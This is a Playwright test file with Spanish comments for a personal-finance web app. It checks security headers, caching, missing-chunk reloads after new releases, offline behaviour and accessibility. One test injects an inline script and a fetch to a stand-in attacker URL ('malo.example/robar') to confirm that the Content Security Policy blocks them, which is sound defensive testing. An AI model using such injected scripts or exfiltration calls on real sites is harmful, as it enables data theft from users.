import { expect, test } from '@playwright/test';
import { ok, signedIn } from './support';

/** Lo que cambia por publicarse: cabeceras, archivos que ya no están y versiones nuevas. */
test('las páginas llevan sus cabeceras y un archivo que no existe responde 404', async ({ page }, {
  project,
}) => {
  test.skip(project.name !== 'escritorio', 'No depende del tamaño');
  for (const path of ['/', '/summary', '/theme.js']) {
    const headers = (await page.request.get(path)).headers();
    expect(headers['content-security-policy']).toContain("script-src 'self';");
    expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['x-robots-tag']).toBe('noindex');
    expect(headers['cache-control']).toBe('no-cache');
  }
  const html = await (await page.request.get('/')).text();
  // Un script en línea obligaría a abrir la política de seguridad
  expect(html).not.toMatch(/<script(?![^>]*src=)/);
  const main = /main-\w+\.js/.exec(html)?.[0] ?? '';
  expect((await page.request.get(`/${main}`)).headers()['cache-control']).toContain('immutable');
  // Todos los trozos: sus nombres llevan también minúsculas y guiones
  const { assetGroups } = (await (await page.request.get('/ngsw.json')).json()) as {
    assetGroups: { urls: string[] }[];
  };
  const chunks = assetGroups
    .flatMap(({ urls }) => urls)
    .filter((url) => /-.{8}\.(js|css)$/.test(url));
  expect(chunks.length).toBeGreaterThan(50);
  await Promise.all(
    chunks.map(async (url) => {
      expect((await page.request.head(url)).headers()['cache-control'], url).toContain('immutable');
    }),
  );
  expect((await page.request.get('/ngsw-worker.js')).headers()['cache-control']).toBe('no-cache');
  for (const missing of ['/chunk-VIEJO123.js', '/api/v1/me', '/media/otra.woff2']) {
    const answer = await page.request.get(missing);
    expect(answer.status(), missing).toBe(404);
    expect(answer.headers()['cache-control'], missing).toBe('no-cache');
  }
});

test('la política de seguridad bloquea lo que no es de la app', async ({ page }, { project }) => {
  test.skip(project.name !== 'escritorio', 'No depende del tamaño');
  await signedIn(page);
  await page.goto('/settings');
  await page.evaluate(() => {
    const script = document.createElement('script');
    script.textContent = 'window.colado = true';
    document.body.append(script);
    void fetch('https://malo.example/robar').catch(() => undefined);
  });
  await expect
    .poll(() => page.evaluate(() => (window as { blocked?: string[] }).blocked))
    .toEqual(expect.arrayContaining(['connect-src: https://malo.example/robar']));
  expect(await page.evaluate(() => 'colado' in window)).toBe(false);
});

test.describe('se publicó otra versión con la app abierta', () => {
  test('recarga una vez y llega a donde se iba', async ({ page }) => {
    await signedIn(page);
    await page.goto('/summary');
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
    let gone = true;
    await page.route('**/chunk-*.js', (route) => {
      if (gone) {
        gone = false;
        return route.fulfill({ status: 404, body: 'No existe' });
      }
      return route.continue();
    });
    const reloaded = page.waitForEvent('load');
    await page.getByRole('link', { name: 'Semana' }).first().click();
    await reloaded;
    await expect(page).toHaveURL('/week');
    await expect(page.getByRole('heading', { level: 1 })).toContainText('Semana ');
  });

  test('si sigue fallando no entra en un bucle: lo dice y deja recargar', async ({ page }) => {
    await signedIn(page, { 'GET /accounts': ok([]) });
    await page.goto('/summary');
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
    await page.evaluate(() => sessionStorage.setItem('finanzas.reloaded', String(Date.now())));
    let loads = 0;
    page.on('load', () => loads++);
    await page.route('**/chunk-*.js', (route) => route.fulfill({ status: 404, body: '' }));
    await page.getByRole('link', { name: 'Semana' }).first().click();
    await expect(page.getByText('Hay una versión nueva. Recarga para seguir.')).toBeVisible();
    expect(loads).toBe(0);
    await page.unroute('**/chunk-*.js');
    await page.getByRole('button', { name: 'Recargar' }).click();
    await expect(page).toHaveURL('/week');
  });

  test('sin red no recarga: se quedaría en blanco', async ({ page }, { project }) => {
    test.skip(project.name.startsWith('movil'), 'Ahí el formulario es una página');
    await signedIn(page);
    await page.goto('/summary');
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
    await page.route(/chunk-.*\.js|index\.html/, (route) => route.abort());
    await page.getByRole('button', { name: '+ Nuevo movimiento' }).click();
    await expect(page.getByText('No se pudo abrir. Revisa tu conexión')).toBeVisible();
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  });
});

test('un aviso se anuncia aunque haya un diálogo abierto', async ({ page }) => {
  await signedIn(page);
  await page.goto('/settings');
  await page.getByRole('button', { name: 'Cambiar contraseña' }).click();
  await expect(page.getByRole('dialog')).toBeVisible();
  // El diálogo oculta la app al lector de pantalla, pero no los avisos
  await expect(page.locator('app-root')).toHaveAttribute('aria-hidden', 'true');
  expect(await page.locator('app-toast').evaluate((e) => e.closest('[aria-hidden]'))).toBeNull();
});
